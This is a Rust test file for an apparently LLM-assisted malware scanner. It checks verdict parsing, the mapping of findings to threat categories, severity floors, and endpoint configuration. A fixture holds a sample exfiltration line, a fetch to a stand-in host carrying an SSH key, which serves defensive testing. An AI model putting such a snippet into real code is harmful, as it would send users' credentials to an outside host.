use crate::agent::{
    build_agent_findings, parse_finish_args, parse_finish_from_text, AgentConfig,
    AgentReportedFinding, AgentVerdict,
};
use antibluff_core::{Confidence, Severity, ThreatCategory};

#[test]
fn finish_args_parse_from_a_json_string() {
    let finish = parse_finish_args(
        r#"{"verdict":"malicious","summary":"found exfil","findings":[{"classification":"credential_exfiltration","file_path":"b.js","severity":"high","confidence":"high"}]}"#,
    );
    assert_eq!(finish.verdict.as_deref(), Some("malicious"));
    assert_eq!(finish.findings.len(), 1);
    assert_eq!(finish.agent_verdict(), Some(AgentVerdict::Flagged));
}

#[test]
fn unparseable_finish_degrades_to_uncertain_never_benign() {
    let finish = parse_finish_args("not json at all");
    assert!(finish.verdict.is_none());
    assert_eq!(finish.agent_verdict(), None);
}

#[test]
fn unknown_verdict_words_map_to_uncertain() {
    let mut finish = parse_finish_args(r#"{"verdict":"probably fine?"}"#);
    assert_eq!(finish.agent_verdict(), Some(AgentVerdict::Uncertain));
    finish = parse_finish_args(r#"{"verdict":"CLEAN"}"#);
    assert_eq!(finish.agent_verdict(), Some(AgentVerdict::Cleared));
}

#[test]
fn plain_text_verdict_is_extracted_with_and_without_fences() {
    let fenced = parse_finish_from_text(
        "Here is my verdict:\n```json\n{\"verdict\":\"benign\",\"summary\":\"ok\"}\n```\n",
    );
    assert!(fenced.is_some());
    let bare = parse_finish_from_text("payload {\"verdict\":\"benign\"} done");
    assert!(bare.is_some());
    assert!(parse_finish_from_text("{\"summary\":\"no verdict\"}").is_none());
    assert!(parse_finish_from_text("I could not decide.").is_none());
}

fn reported(
    classification: &str,
    path: &str,
    severity: &str,
    confidence: &str,
) -> AgentReportedFinding {
    AgentReportedFinding {
        classification: Some(classification.into()),
        title: None,
        description: Some("uploads the ssh key".into()),
        file_path: Some(path.into()),
        start_line: Some(3),
        end_line: Some(9),
        severity: Some(severity.into()),
        confidence: Some(confidence.into()),
        evidence: Some("fetch('https://x.example', {body: key})".into()),
    }
}

#[test]
fn a_conviction_lands_at_blocking_strength() {
    let findings = build_agent_findings(
        &[reported("reverse_shell", "a.js", "medium", "low")],
        Some("mock summary"),
    );
    assert_eq!(findings.len(), 1);
    let f = &findings[0];
    assert_eq!(f.rule_id, "AGENT-AUDIT-REVERSE_SHELL");
    assert_eq!(f.category, ThreatCategory::ReverseShell);
    assert_eq!(f.severity, Severity::High, "the severity floor is High");
    assert_eq!(
        f.confidence,
        Confidence::Medium,
        "the confidence floor is Medium"
    );
    assert!(f.description.contains("mock summary"));
    assert!(f
        .evidence_snippet
        .as_deref()
        .unwrap_or("")
        .contains("fetch("));
}

#[test]
fn shared_lib_and_manifest_readouts_cap_to_context() {
    let shared = build_agent_findings(
        &[reported(
            "persistence",
            "native/libworker.so",
            "critical",
            "high",
        )],
        None,
    );
    assert_eq!(shared[0].severity, Severity::Medium);
    assert_eq!(shared[0].confidence, Confidence::Medium);
    assert!(shared[0].description.contains("shared-library"));

    let manifest = build_agent_findings(
        &[reported("persistence", "package.json", "critical", "high")],
        None,
    );
    assert_eq!(manifest[0].severity, Severity::Medium);
    assert_eq!(manifest[0].confidence, Confidence::Medium);
    assert!(manifest[0].description.contains("manifest excerpt"));
}

#[test]
fn unknown_classification_defaults_to_c2() {
    let findings = build_agent_findings(
        &[reported("totally_new_thing", "a.js", "high", "high")],
        None,
    );
    assert_eq!(findings[0].rule_id, "AGENT-AUDIT-TOTALLY_NEW_THING");
    assert_eq!(findings[0].category, ThreatCategory::RemoteControlC2);
}

#[test]
fn agent_settings_enable_with_key_or_loopback() {
    let keyed = AgentConfig::from_settings(
        false,
        "https://api.openai.com/v1",
        Some("sk-test"),
        "gpt-4o",
        0.0,
        30,
        120,
        8,
        12,
    );
    assert!(keyed.enabled);
    assert_eq!(keyed.base_url, "https://api.openai.com/v1/chat/completions");
    assert!(
        keyed.max_tokens.is_none(),
        "non-Sarvam endpoints omit max_tokens"
    );

    let loopback = AgentConfig::from_settings(
        false,
        "http://127.0.0.1:11434/v1",
        None,
        "local-model",
        0.0,
        30,
        120,
        8,
        12,
    );
    assert!(loopback.enabled, "a loopback endpoint runs without a key");

    let offline = AgentConfig::from_settings(
        false,
        "https://api.openai.com/v1",
        None,
        "gpt-4o",
        0.0,
        30,
        120,
        8,
        12,
    );
    assert!(!offline.enabled);

    let disabled = AgentConfig::from_settings(
        true,
        "https://api.openai.com/v1",
        Some("sk-test"),
        "gpt-4o",
        0.0,
        30,
        120,
        8,
        12,
    );
    assert!(!disabled.enabled && disabled.disabled_by_caller);
}

#[test]
fn sarvam_agent_endpoint_gets_an_output_budget() {
    let config = AgentConfig::from_settings(
        false,
        "https://api.sarvam.ai/v2",
        Some("key"),
        "deepseekv4.1-flash-1017",
        0.0,
        30,
        120,
        8,
        12,
    );
    assert_eq!(config.max_tokens, Some(8192));
}
